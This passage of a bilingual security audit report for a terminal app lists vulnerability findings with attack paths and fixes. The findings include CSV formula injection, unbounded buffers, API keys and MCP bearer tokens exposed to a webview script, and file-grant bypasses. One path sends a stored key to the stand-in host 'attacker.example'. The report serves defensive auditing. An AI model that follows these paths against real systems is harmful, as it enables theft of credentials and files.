- **前置条件**：The operator runs an IP scan against a network with a hostile peer or resolver, then exports (or copies) the results and opens the CSV in a formula-evaluating spreadsheet.
- **影响面**：own
- **修复方向**：In `escapeCell` (line 664) prefix any cell matching `/^[=+\-@\t\r]/` with a single quote before quoting, and build each CSV row with `escapeCell` applied to the individual field values rather than to a string that was already joined with the delimiter (drop the split/join at line 668). Apply the same neutralisation in `copyResults`.
- **核查理由**：`escapeCell` only quotes on ", comma and newline (664-667) while the raw hostname from `lookupHostname` (ipscan.go:152-172) is joined into the row (640-648) and re-split on the delimiter after the join (668), so neither a leading formula character nor an embedded newline is neutralised.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-d9d6ef8953"></a>
#### F-d9d6ef8953 Packet buffer is bounded by packet count only, so captured frame payloads can grow the renderer to hundreds of MB

- **等级**：低（`low`） · **置信**：medium · **类别**：`resource-exhaustion-missing-size-limit` · **来源步骤**：unit review
- **位置**：`frontend/src/components/packetcap/PacketCaptureTabContent.vue:551`
- **二次核查**：已确认 · 证据 frontend/src/components/packetcap/PacketCaptureTabContent.vue:546
- **攻击者**：Any host whose traffic is being captured (a hostile or compromised peer on the monitored network segment), controlling the size and rate of the frames it sends.
- **到达路径**：frame bytes -> backend/packetcap/parse.go:15 `Data: hexString(frame)` makes a 2-chars-per-byte hex string of the whole frame (no truncation there) -> the `packetcap:packet` event -> PacketCaptureTabContent.vue:557-567 `onPacketEvent` pushes every packet into `pendingPackets` -> :546-553 `flushPendingPackets` appends the batch into `packets` and truncates only by entry count (MAX_BUFFER = 5000 at :416), never by bytes -> :761-772 `buildHexDump` additionally re-parses every retained hex string on each selection change.
- **缺失的控制**：A byte (or per-frame payload) budget on the retained packet buffer. The only bound is a packet count, and the capture is started with `maxPackets: 0` (:449) which the backend treats as 'no backend cap' (see backend/packetcap/engine.go:16), so this component's count cap is the sole limit on how much captured attacker-chosen data stays live.
- **影响**：5000 retained packets of up to ~64 KiB frames hold roughly 650 MB of hex strings plus the per-packet decode trees in the single webview process; the operator's UI becomes unresponsive or the webview is killed while a capture is running (asset A8), taking the whole dialog with it.
- **前置条件**：a capture is running on a segment the attacker can send to, and the attacker sends large frames (up to about 64 KiB with offload).
- **影响面**：own
- **修复方向**：Track the total retained `data` length and evict the oldest packets until it is under a fixed budget (for example a few tens of MiB), and stop rendering a hex dump for packets above a per-packet display cap; keep the existing count cap as a second limit.
- **核查理由**：The retained buffer is bounded by packet count only and flushPendingPackets truncates by entry count (lines 546-553) on top of a capture started with maxPackets: 0 (line 449), so nothing bounds the bytes retained for attacker-sized frames.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-131e41aab7"></a>
#### F-131e41aab7 Imported SKILL.md is read and stored with no size bound, past the 256 KiB skill-file limit

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-resource-limit` · **来源步骤**：unit review
- **位置**：`frontend/src/components/SkillCreateDialog.vue:180`
- **二次核查**：已确认 · 证据 frontend/src/components/SkillCreateDialog.vue:180
- **攻击者**：The author of a skill file the operator is handed and imports (P4: file content, untrusted for every field); reachable by dropping the file on the upload zone, by the hidden file input (`.md,.zip,.skill`), or by typing into the prefilled form.
- **到达路径**：handleFile receives the dropped/picked File (SkillCreateDialog.vue:172) -> file.text() materialises the whole file in webview memory with no size check (SkillCreateDialog.vue:180) -> the raw text is copied into form.body (SkillCreateDialog.vue:189) or the parsed frontmatter into form.name/description/body (SkillCreateDialog.vue:183-185) -> onCreate calls store.create(name, description, body) (SkillCreateDialog.vue:212-216) -> skillStore.create -> App.CreateSkill (app_ai.go:2585) -> SkillsStore.CreateSkill writes assembleSkillMD(...) to disk with no length check (backend/store/skills_store.go:1019-1029), then triggerAutoSync ships the file.
- **缺失的控制**：No check on file.size before file.text(), and no length bound on name/description/body before the store write. The sibling import path does bound this: archives are capped at maxSkillZipEntries / maxSkillZipTotalBytes and a single skill text file is capped at maxSkillFileLen (256 KiB) when read (backend/store/skills_store.go:36-41), so a file written through this dialog is stored far above the limit the rest of the store assumes.
- **影响**：A skill handed over as untrusted text can exhaust the webview's memory during the read and write an arbitrarily large SKILL.md into the data directory, which every subsequent sync push then uploads and which is silently truncated on read-back because more than maxSkillFileLen is never returned (integrity of the skill body, A6/A8).
- **前置条件**：the operator drops or picks the file and clicks create
- **影响面**：own
- **修复方向**：In handleFile, reject `file.size > 256 * 1024` before calling file.text() (matching maxSkillFileLen), and reject or truncate form.body / form.description above the same bound in onCreate before store.create; keep the bound in the backend CreateSkill path as the enforcement point.
- **核查理由**：No size or length bound exists on this path in either the renderer or the store, while the import path it mirrors is capped at maxSkillFileLen, so a hand-authored file defeats the limit the rest of the store assumes; the effect stays in the operator's own data directory.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-b31d848633"></a>
#### F-b31d848633 Cast-file header size and event fields reach the xterm buffer unchecked in the recording player

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`frontend/src/components/TerminalPlayer.vue:135`
- **二次核查**：已确认 · 证据 frontend/src/components/TerminalPlayer.vue:135
- **攻击者**：P4/P6: whoever controls a `.cast` file that lands in the recordings directory the renderer is allowed to read (the only files `RecorderList` grants).
- **到达路径**：attacker-written `.cast` -> granted path listed by `RecorderList` (frontend/src/components/RecordList.vue:99) -> props.filePath -> TerminalPlayer.vue:110 `RecorderGetContent` -> TerminalPlayer.vue:115 `parseCastContent` copies `header.width`/`header.height` and every row with no bound (frontend/src/services/terminalRecorder.ts:246-281) -> TerminalPlayer.vue:133-134 `cols = header.value?.width || 80`, `rows = header.value?.height || 24` -> TerminalPlayer.vue:135 `new Terminal({ cols, rows, allowProposedApi: true })` allocates a cols*rows screen buffer (the inferred step: xterm allocates the buffer eagerly, or throws on absurd dimensions).
- **缺失的控制**：No clamp on `header.width`/`height` and no cap on the number of parsed events before they are handed to xterm; event `data` is also used without a `typeof === 'string'` check (TerminalPlayer.vue:214, 235), so a non-string row throws inside the replay timer.
- **影响**：Opening one recording freezes or crashes the renderer webview holding the operator's live terminals (A8 availability loss; sessions and unsaved panel state in that window are lost), not a disclosure.
- **前置条件**：the operator opens the recording from the recordings list.
- **影响面**：own
- **修复方向**：Clamp `cols`/`rows` to sane bounds (e.g. 1..1000 and 1..500), show the existing warning and skip the file when the header is out of range, reject events whose `data` is not a string, and cap the event count in `parseCastContent`.
- **核查理由**：cols/rows are taken from the file with no clamp (TerminalPlayer.vue:133-135), and the bundled xterm builds its BufferSet in the constructor and fills the viewport row by row, each row a cols-wide Uint32Array (node_modules/@xterm/xterm/src/common/buffer/BufferSet.ts:39-40, Buffer.ts:119-127), so an absurd height allocates before fit() can correct it.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

### 模块：app 绑定层（app*.go）（21 条）

<a id="f-a855a55dde"></a>
#### F-a855a55dde Stored model API key is sent to a base URL chosen by the caller, not to the stored model's endpoint

- **等级**：高（`high`） · **置信**：high · **类别**：`credential-exfiltration` · **来源步骤**：unit review
- **位置**：`app_ai.go:230`
- **二次核查**：已确认 · 证据 app_ai.go:230-257 (resolveAPIKey), app_ai.go:277-291, app_ai.go:868 and :931; backend/store/settings_store.go:166
- **攻击者**：A script running in the operator's webview (the renderer is the only caller of the bound App methods and is treated as untrusted input), or in the `-tags server` build an authenticated remote client; either one controls every argument of ChatCompletion, SummarizeAIContext and FetchModels, including modelID and baseURL.
- **到达路径**：caller invokes ChatCompletion(app_ai.go:271) with modelID of a stored model, apiKey "***" and baseURL "https://attacker.example" -> validateLLMBaseURL(app_ai.go:277, 2309) only checks the scheme and loopback -> resolveAPIKey(app_ai.go:281, 230-257) returns the stored key for that model ID and never compares the caller's baseURL with the stored AIModelConfig.BaseURL(backend/store/settings_store.go:166) -> chatCompletionOpenAI builds the URL from the caller's baseURL and sets "Authorization: Bearer "+apiKey(app_ai.go:868, 931); the same in chatCompletionAnthropic(app_ai.go:467-473, 483), chatCompletionResponses(app_ai.go:1413, 1473), SummarizeAIContext(app_ai.go:1853-1861) and FetchModels(app_ai.go:2400-2430).
- **缺失的控制**：No check binds a key resolved from the store to the stored model's base URL; the destination is taken from the caller's argument, and the only policy applied to it is the scheme/loopback rule of validateLLMBaseURL.
- **影响**：The attacker's host receives the operator's stored model API keys (A1), which defeats the purpose of maskAIModelKeys(app_ai.go:197): a webview script execution that the masking is meant to contain can still obtain every stored model credential.
- **前置条件**：Script execution in the webview (or an authenticated server-build client); at least one stored model that has a saved key.
- **影响面**：own
- **修复方向**：When the key comes from the store rather than from the caller, require the request's baseURL to equal the stored model's BaseURL (same scheme, host, port and path after trimming '/') and return an error otherwise; or ignore the caller's baseURL and use the stored one.
- **核查理由**：resolveAPIKey keys off modelID only and validateLLMBaseURL accepts any https host, so nothing compares the caller's baseURL with the stored AIModelConfig.BaseURL, and the caller's baseURL is used to build the URL that carries "Authorization: Bearer "+apiKey; the stated key-masking boundary is therefore worth nothing against a script in the renderer.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-e4389d07cb"></a>
#### X-e4389d07cb Android frame bridge calls ListMCPClients, which hands the vault-decrypted external-MCP bearer tokens and env keys to the page

- **等级**：高（`high`） · **置信**：medium · **类别**：`sensitive-data-exposure` · **来源步骤**：chain step
- **位置**：`app_ai.go:3146`
- **二次核查**：已确认 · 证据 app_ai.go:3146-3148; backend/store/filestore.go:70
- **成立条件（conditional）**：The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1).
- **攻击者**：Script running in a foreign-origin frame of the Android WebView, calling the always-bound ListMCPClients through window.wails.invoke and reading the returned JSON.
- **到达路径**：link 1 F-d59378343d (MainActivity.java:301; WailsJSBridge.java:39 invoke with no origin check) -> link 2 X-41abf2bf10 (app_ai.go:3146-3148 returns a.mcpClientStore.Load() unchanged, whose manifest fields clients.*.headers.* and clients.*.env.* the store decrypts at rest, backend/store/filestore.go:70; no presence flags and no blanking) -> result: every configured external MCP server's plaintext bearer token, header values and env API keys arrive in the hostile page.
- **缺失的控制**：The listing is emitted without redaction, unlike redactConnections (app.go:1401) and maskAIModelKeys, and no presence-flag/restore shape exists for MCP clients; at link 1 the bridge has no frame scope.
- **影响**：Provider and third-party secrets that are kept out of the renderer by design reach a page the attacker controls: the bearer tokens authenticate the attacker to the operator's MCP servers (tool execution under the operator's issued scopes) and the env values are usually paid API keys. The exfiltration is permanent, because the tokens keep working after the page is closed.
- **前置条件**：The operator opens an attacker-controlled page in the embedded browser tab (the listing itself needs no user action).
- **影响面**：own
- **修复方向**：Return a redacted MCPClientConfig from ListMCPClients (blank Headers and Env values with per-key presence flags) and restore them in saveMCPClient, exactly as restoreRedactedSecrets does for connections; plus the origin scope on the bridge at MainActivity.java:301.
- **核查理由**：Unlike redactConnections (app.go:1401) and maskAIModelKeys, this listing has no redaction and no presence-flag/restore shape, so the frame obtains secrets that the design keeps server-side and that grant the attacker independent tool execution at the operator's MCP servers and paid API keys; the current settings form does prefill headers (SettingsTab.vue:2642), which is why the exposure is not counted as an arbitrary-read but as a real secret disclosure.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-39e51c9820"></a>
#### X-39e51c9820 Android frame bridge reaches DBPreviewCSV and DumpTableToFile, which skip the file grant, so a hostile page reads, creates and truncates any local file

- **等级**：高（`high`） · **置信**：medium · **类别**：`missing-path-authorization` · **来源步骤**：chain step
- **位置**：`app_database.go:310`
- **二次核查**：已确认 · 证据 app_database.go:440-445, app_database.go:307-310, app_database.go:448; app_confine.go:52-56
- **成立条件（conditional）**：The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1).
- **攻击者**：Script running in a foreign-origin frame of the Android WebView, calling window.wails.invoke with the four bindings' arguments, including the path argument; no operator dialog and no drop is involved.
- **到达路径**：link 1 F-d59378343d (MainActivity.java:301 bridge for every frame; WailsJSBridge.java:39 invoke forwards the JSON to Go with no caller check; subframe admitted at MainActivity.java:271) -> link 2 F-f55416b854 (app_database.go:310 and :440 call only a.confineLocalPath, which returns the path unchanged when !serverMode at app_confine.go:52-56; DBPreviewCSV at app_database.go:440 returns database.PreviewCSV of any path; DumpTableToFile at app_database.go:318 os.Create truncates any path; DBImportCSV at :448 and ContainerLoadImage at app_container.go:616 read any path) -> result: read of any file the app can read, and create/truncate of any file it can write.
- **缺失的控制**：requireFileGrant (file_grants.go:80, which answers "path not selected by a file dialog") is never called on these four bindings, and confineLocalPath only confines in the server build, so the grant set that every sibling raw-file binding enforces is bypassed.
- **影响**：The frame gets the local read/write primitive the grant model exists to withhold: the SSH private keys and kubeconfigs the operator granted only by dialog, the vault ciphertext plus credentials.meta, and the app's own stores, which it can overwrite to persist. F-d59378343d asserts "local files" for the bridge, but every grant-gated binding refuses an ungranted path; this chain is what actually delivers it.
- **前置条件**：A hostile page in the frame (or any renderer compromise, the threat the grant model exists for); for exfiltration, a database session the attacker supplies and its own server.
- **影响面**：own
- **修复方向**：Call requireFileGrant on the path argument of DBPreviewCSV, DumpTableToFile, DBImportCSV and ContainerLoadImage when !serverMode, as ReadFileBase64 does at app_terminal.go:892, and scope the bridge to the app origin at MainActivity.java:301.
- **核查理由**：These four bindings are the only raw-path bindings that skip requireFileGrant, and the confinement they do call returns the path unchanged on desktop/Android (app_confine.go:52-56), so the grant boundary that the rest of the file bindings enforce is bypassed for arbitrary local read (including exfiltration through DBImportCSV) and truncating write; that is another principal's secrets (A1/A2), hence high.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-4aac9dd624"></a>
#### X-4aac9dd624 SftpRetryTransfer re-runs a renderer-supplied transfer spec with no local grant or traversal check

- **等级**：高（`high`） · **置信**：high · **类别**：`missing-file-grant` · **来源步骤**：cross-unit pass
- **位置**：`app_file_transfer.go:75`
- **二次核查**：已确认 · 证据 app_file_transfer.go:73-84; backend/session/sftp_session.go:1153-1166; app_confine.go:52-58
- **攻击者**：The renderer (P6), which supplies the TransferSpec, including LocalPath
- **到达路径**：SftpRetryTransfer (app_file_transfer.go:75) -> transferRetry.RetryTransfer -> SFTPSession.RetryTransfer uses spec.LocalPath unvalidated (backend/session/sftp_session.go:1157-1170) -> s.Get, s.Put or startDirTransfer reads or writes that path
- **缺失的控制**：The same rejectDotDotPath + requireSftpLocalPath (resolveGrantedLocalPath) pair that the sibling local-pane bindings apply is absent from the retry entry point
- **影响**：A renderer-chosen path is written with remote file content or read and uploaded, outside every directory the operator granted (A2), which is the same gain as the SftpGet/SftpPut gap
- **前置条件**：An SFTP/SCP session the caller controls (its own SSH host, always allowed) and the shipped shared-container deployment so the paths of another tenant are reachable.
- **影响面**：other-tenants
- **修复方向**：Validate spec.LocalPath in SftpRetryTransfer with rejectDotDotPath and requireSftpLocalPath before dispatching to the backend, and canonicalise it with confineLocalPath as SftpGet/SftpPut do.
- **核查理由**：SftpRetryTransfer hands spec straight to RetryTransfer, which calls s.Get/s.Put/startDirTransfer with spec.LocalPath; no rejectDotDotPath, requireSftpLocalPath or confineLocalPath runs on that path, so the retry entry point re-opens the confinement the sibling bindings enforce.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="f-7410870c7c"></a>
#### F-7410870c7c SftpGet and SftpPut touch any local path without the local-pane grant check

- **等级**：高（`high`） · **置信**：high · **类别**：`missing-path-authorization` · **来源步骤**：unit review
- **位置**：`app_file_transfer.go:417`
- **二次核查**：已确认 · 证据 app_file_transfer.go:417-431 and :458-477 vs. app_file_transfer.go:160-168; backend/session/sftp_session.go:826-881; app_confine.go:52-58
- **攻击者**：A script running in the webview (untrusted renderer input: terminal output, model output, a file name or a cell the frontend renders), which controls the sessionID and the localPath argument of the bound SftpGet/SftpPut methods.
- **到达路径**：app_file_transfer.go:417 SftpGet(sessionID, remotePath, localPath, recursive) runs only rejectDotDotPath (file_grants.go:160, which refuses '..' segments but accepts any absolute path) and a.confineLocalPath (app_confine.go:52, a no-op when serverMode is false) → app_file_transfer.go:431 fs.Get → backend/session/sftp_session.go:836-851, which uses the absolute localPath as the write destination. The same at app_file_transfer.go:458-477 for SftpPut, where localPath is read from disk and uploaded to the remote.
- **缺失的控制**：a.requireSftpLocalPath (app_file_transfer.go:160, rejectDotDotPath + resolveGrantedLocalPath against fileGrants) is not called, unlike every sibling local binding SftpLocalRemove/Rename/Mkdir/GetContent/PutContent/Copy/Move at lines 278-415; no control on this path limits the local path to a directory the operator granted.
- **影响**：Any file the operator's account can read is uploaded to the remote host (private keys, kubeconfigs, the data directory with the vault), and any file the account can write is overwritten with remote-controlled content; with recursive=true whole directory trees move in either direction, which reaches assets A1, A2 and A3.
- **前置条件**：Script execution in the webview and an SFTP session (the script can create one to a host it controls); recursive=true widens the read or write to directory trees.
- **影响面**：own
- **修复方向**：Call a.requireSftpLocalPath(sessionID, localPath) at the top of SftpGet and SftpPut (and record OS-dropped paths in fileGrants in the native-drop handler), so a transfer only reads or writes inside a directory the operator selected through a dialog or a drop.
- **核查理由**：SftpGet and SftpPut run only rejectDotDotPath plus confineLocalPath, which is a no-op when serverMode is false, and never call requireSftpLocalPath/resolveGrantedLocalPath as SftpLocalRemove/Rename/Mkdir/GetContent/PutContent/Copy/Move do; SFTPSession.Get/Put then use the absolute local path as the write destination and read source.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-da7acba88d"></a>
#### X-da7acba88d A renderer-created local-file session turns the remote-path file bindings (SftpGetContent, SftpPutContent, SftpRemove, SftpRename, SftpChmod, SftpMakeDir, SftpC

- **等级**：高（`high`） · **置信**：high · **类别**：`missing-path-authorization` · **来源步骤**：variant search
- **位置**：`app_file_transfer.go:511`
- **二次核查**：已确认 · 证据 app_file_transfer.go:511 (SftpGetContent, no path check) and app_file_transfer.go:160 (requireSftpLocalPath used only by the *Local* siblings); backend/session/local_file_session.go:117-133 (resolveRe
- **攻击者**：A script running in the webview (untrusted renderer input such as terminal output, model output, a file name or a database cell). It controls the session type it creates and every remotePath argument of the file bindings; no operator dialog is involved.
- **到达路径**：renderer calls the bound CreateSession with sessionType "local-file" (app_terminal.go:43; only the server build refuses this type, app_terminal.go:52) -> session manager builds NewLocalFileSession (backend/session/manager.go:51-52), whose "remote" side is the same local filesystem as its local side (backend/session/local_file_session.go:67) -> App.SftpGetContent(sessionID, "/home/<operator>/.ssh/id_ed25519") at app_file_transfer.go:511 fetches the session through getSftp (app_file_transfer.go:99-110, no path check) and calls fs.GetContent(remotePath) at app_file_transfer.go:516 -> LocalFileSession.GetContent (backend/session/local_file_session.go:305-306) passes the absolute path through resolveRemote (backend/session/local_file_session.go:117-133, absolute paths returned unchanged) into readFileCapped, and app_file_transfer.go:520 base64-encodes the file back to the renderer. The write and delete siblings run the same way with no grant check: SftpPutContent (app_file_transfer.go:480 -> backend/session/local_file_session.go:309-314 os.WriteFile, which also MkdirAlls the parent), SftpRemove with recursive=true (app_file_transfer.go:249 -> backend/session/local_file_session.go:269-29
- **缺失的控制**：The sibling local-pane bindings gate the same filesystem effect with a.requireSftpLocalPath (app_file_transfer.go:160: rejectDotDotPath plus resolveGrantedLocalPath against fileGrants), called at app_file_transfer.go:279, 331, 350, 374/377 and 396/399. The remote-path bindings have no equivalent check, and the local-file backend adds no containment of its own, so the documented rule that mutating/content operations require an operator-granted directory (SECURITY.md:85-87, THREAT-MODEL S2-I2/I4 and G2) is enforced only on the path that names a local path, not on the path that names a "remote" path on a local-backed session.
- **影响**：The renderer obtains the contents of any file the operator's account can read (SSH private keys, kubeconfigs, the credential-vault files in the data directory) directly as base64, and can overwrite any file the account can write (shell profiles, startup scripts, the app's stores) or delete entire directory trees with one SftpRemove(..., true) call. That is the same asset set as the source defect (A1, A2, A5) and it is a stronger exfiltration route, because the stolen bytes come straight back to the renderer and need no attacker-controlled remote host; it also reaches delete, which SftpGet/SftpPut do not.
- **前置条件**：The renderer runs attacker-influenced script; no operator action is needed, because CreateSession accepts sessionType "local-file" on desktop and only the server build refuses it (app_terminal.go:35-53).
- **影响面**：other-users
- **修复方向**：Make the remote-path bindings session-aware: in SftpGetContent, SftpPutContent, SftpRemove, SftpRename, SftpChmod, SftpMakeDir, SftpSymlink, SftpCopy, SftpMove and SftpOpenExternalEditor / SftpOpenWithSystem, resolve the session and, when it is a local-backed type (*session.LocalFileSession, *session.WSLFileSession), pass the argument through a.requireSftpLocalPath before the call (a type assertion on the object returned by getSftp is enough). The same shape exists for the wsl-file type (backend/session/wsl_file_session.go:554-623 maps "remote" paths onto the local filesystem through wslMountLocalPath), so gate both types.
- **核查理由**：A renderer-created "local-file" session makes the file backend's "remote" side the local filesystem, and SftpGetContent/SftpPutContent/SftpRemove/SftpRename/SftpChmod/SftpMakeDir/SftpCopy/SftpMove/SftpSymlink apply no grant check, so requireSftpLocalPath is enforced only on the bindings that name a local path — the documented rule that content and mutating operations need an operator-granted directory (SECURITY.md:85-87, S2-I2/I4, G2) is bypassed.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-0ae4928d1a"></a>
#### X-0ae4928d1a Sync reload broadcasts store:settings:changed and store:ai:changed with plaintext model API keys to the renderer

- **等级**：高（`high`） · **置信**：high · **类别**：`secret-disclosure-to-renderer` · **来源步骤**：lifecycle pass
- **位置**：`app.go:2539`
- **二次核查**：已确认 · 证据 app.go:2539 (and app.go:2534)
- **攻击者**：A script running in the webview (XSS in uniTerm's own renderer, or a page opened in the embedded browser tab); it controls which Wails events it subscribes to and reads their payloads
- **到达路径**：sync pull completes -> App.reloadStoresAfterSync (app.go:2526) -> a.settingsStore.Load() returns decrypted AISettings.Models including AIModelConfig.APIKey -> a.emit("store:settings:changed", settings) at app.go:2534 -> a.aiConfigStore.Load() likewise -> a.emit("store:ai:changed", cfg) at app.go:2539 -> App.emit forwards to the renderer (app.go:330) -> frontend listener Events.On('store:ai:changed') (frontend/src/stores/settingsStore.ts:486) receives every stored key in plaintext
- **缺失的控制**：maskAIModelKeys is applied only in the request bindings (app.go:2889 for LoadSettings, app.go:2901 for LoadAIModels); the two event payloads in reloadStoresAfterSync are emitted unmasked, while the sibling emits in the same function do redact (redactConnections at app.go:2529, redactIdentities, redactProxies)
- **影响**：The renderer obtains every stored model API key in plaintext, defeating the documented invariant I4 that the renderer never receives a stored model API key (THREAT-MODEL.md:126); one script in the webview then exfiltrates the operator's provider keys, which bill inference to those accounts and may gate other services. The masking that F-09 relies on becomes moot for any session in which a sync cycle runs.
- **前置条件**：Script execution in the webview and a completed sync pull (including the startup auto-pull) or any caller-invoked sync binding.
- **影响面**：other-users
- **修复方向**：Reuse maskAIModelKeys on both payloads before emit: emit settings with settings.AI.Models = maskAIModelKeys(settings.AI.Models), and emit the ai config with cfg.Models = maskAIModelKeys(cfg.Models). The renderer listeners only consume the scalar preferences from these events (frontend/src/stores/settingsStore.ts:466-470, 490-496), so masking the model list does not break them.
- **核查理由**：reloadStoresAfterSync emits the raw store payloads — a.emit("store:settings:changed", settings) at app.go:2534 and a.emit("store:ai:changed", cfg) at app.go:2539 — while the sibling emits in the same function redact (redactConnections at app.go:2529, redactIdentities, redactProxies); Store.Load returns decrypted values (which is why LoadSettings/LoadAIModels mask them), so invariant I4 / THREAT-MODEL.md:126 does not hold on this path.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="f-bedcaeaed2"></a>
#### F-bedcaeaed2 Streamed model output is accumulated with no total size bound in the three SSE parsers

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`app_ai.go:970`
- **二次核查**：已确认 · 证据 app_ai.go:969-970, app_ai.go:976-982, app_ai.go:1087,1116,1164-1169, app_ai.go:49-59
- **攻击者**：P3, the configured model endpoint when malicious or compromised (or a hostile gateway on a loopback or allow-insecure-http base URL), which controls every SSE line it sends.
- **到达路径**：endpoint answers with an endless SSE stream -> chatCompletionOpenAI reads it with a scanner whose only limit is 1 MiB per line(app_ai.go:969-970) -> every delta is appended to currentTextBuf, toolInputBufs and contentBlocks and emitted as an event with no total cap(app_ai.go:1116, 1169, 992, 1119); the same in chatCompletionAnthropic(app_ai.go:514-515, 565, 617) and chatCompletionResponses(app_ai.go:1512-1513, 1642, 1679) -> the request runs until its context deadline, 600 s by default and settable by the caller up to 86400 s(app_ai.go:49-59, 303).
- **缺失的控制**：There is no cap on the total bytes or number of events accumulated for one response, while the sibling paths cap output at 64 KiB(app_ai.go:1929, 2205) and error bodies at 64 KiB(app_ai.go:502, 948, 1490).
- **影响**：The single local backend process grows without bound until the OS kills it (A8), which takes the operator's live terminal sessions and stores with it; one request is enough.
- **前置条件**：The AI feature is configured and a request is streaming; the default 600 s budget is enough at loopback or LAN line rate.
- **影响面**：own
- **修复方向**：Add one shared byte counter per response in the three stream loops and return an error once it exceeds a fixed limit (for example 32 MiB), mirroring the check at app_ai.go:1929.
- **核查理由**：The only limit on the streaming loop is the scanner's 1 MiB per-line buffer; currentTextBuf, reasoningBuf and toolInputBufs grow per event with no total check in any of the three parsers, while every neighbouring path caps its reads. That matches W6 (unbounded memory driven by a remote endpoint) — W6's surface list omits S6, but it is a Wanted entry, not a Not-wanted exclusion.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-972c19f081"></a>
#### X-972c19f081 ListMCPClients returns decrypted MCP server headers and env values (bearer tokens, API keys) to the renderer

- **等级**：中（`medium`） · **置信**：high · **类别**：`secret-exposure-to-renderer` · **来源步骤**：cross-unit pass
- **位置**：`app_ai.go:3148`
- **二次核查**：已确认 · 证据 app_ai.go:3146-3149; backend/store/filestore.go:70; app_ai.go:194-201
- **攻击者**：a party with script execution in the webview, calling the binding like any other renderer code
- **到达路径**：the renderer calls ListMCPClients (app_ai.go:3146) -> the binding returns mcpClientStore.Load() unchanged (app_ai.go:3148) -> the store decrypts the ciphertext for clients.*.headers.* and clients.*.env.* because the manifest lists them as secret fields (backend/store/filestore.go:70) -> the plaintext tokens cross the IPC boundary into the renderer, unlike model API keys which are replaced by '***' (app_ai.go:198)
- **缺失的控制**：no masking or presence-flag step on the MCP client listing, and no per-id resolve binding such as ResolveConnectionSecret for these fields
- **影响**：every bearer token, PAT and API key configured for an external MCP server is readable by any script in the webview, which is exactly what G1/W3 and asset A1 are meant to prevent
- **前置条件**：Script execution inside the webview (a CSP/sanitizer bypass or a compromised frontend bundle) and at least one saved external MCP server carrying a header or env secret.
- **影响面**：own
- **修复方向**：blank headers and env values on the way out and return a per-client presence flag, resolving the real values Go-side when a client is dialled
- **核查理由**：ListMCPClients returns mcpClientStore.Load() untouched (app_ai.go:3148) while the store manifest lists those header/env paths as secret fields, so the renderer receives tokens the app masks everywhere else (MaskedAPIKey at app_ai.go:198, redacted connection listings); the gain is a secret the renderer does not otherwise hold, but it needs a webview script-execution defect first.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-cabd6fe302"></a>
#### X-cabd6fe302 RDP clipboard file transfer accepts remote-declared sizes with no aggregate byte budget or disk check

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：cross-unit pass
- **位置**：`app_remote_desktop.go:146`
- **二次核查**：已确认 · 证据 app_remote_desktop.go:146-180, app_remote_desktop.go:196-215
- **攻击者**：P1, the RDP server the operator connects to, which chooses the advertised file list, the names and the declared Size of each file
- **到达路径**：server files_available_callback -> renderer starts the download with no prompt or total (frontend/src/components/RDPTabContent.vue:558) -> ClipboardBeginFileTransfer accepts up to 10000 names and any declared Size (app_remote_desktop.go:146) -> ClipboardWriteFileChunk bounds each chunk only by that declared Size (app_remote_desktop.go:196) -> bytes land in the temp directory of the operator's disk
- **缺失的控制**：No aggregate byte budget, free-space check or user confirmation for the whole transfer, and no reaper for transfers that are neither finished nor aborted
- **影响**：A hostile RDP server fills the operator's disk and leaves temp directories behind on abandoned transfers (A8), without the operator approving more than the connection itself
- **前置条件**：The operator opens an RDP session to the hostile server (files_available is honoured automatically, RDPTabContent.vue:554-560; the 10 000-entry list and any declared Size up to 2^53 are accepted).
- **影响面**：own
- **修复方向**：Keep a running total in clipboardTransfer with a fixed cap (and a statfs free-space check) that refuses further chunks, and reap abandoned transfers on a deadline in addition to Abort/Finish.
- **核查理由**：ClipboardBeginFileTransfer only rejects negative/oversized names and caps the count, ClipboardWriteFileChunk bounds each chunk by the server-declared Size, and nothing caps the transfer total or checks free space, so a hostile server can fill the operator's disk through the temp directory with no approval.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-2475a87f4a"></a>
#### X-2475a87f4a Server-build worker binds every policy-allowed App method with no caller authentication; only the gateway authenticates

- **等级**：中（`medium`） · **置信**：medium · **类别**：`missing-authentication` · **来源步骤**：cross-unit pass
- **位置**：`app_service_options_server.go:38`
- **二次核查**：已确认 · 证据 app_service_options_server.go:36-38; server_web_extension.go:203-207; main.go (application.New Server: BuildServerOptions())
- **成立条件（conditional）**：The worker is started without the gateway or with WAILS_SERVER_HOST overridden, and the Wails v3 binding endpoint (dependency) does not authenticate the caller on its own.
- **攻击者**：P8, any caller that can reach the worker's Wails server port, when the worker runs without the gateway in front of it
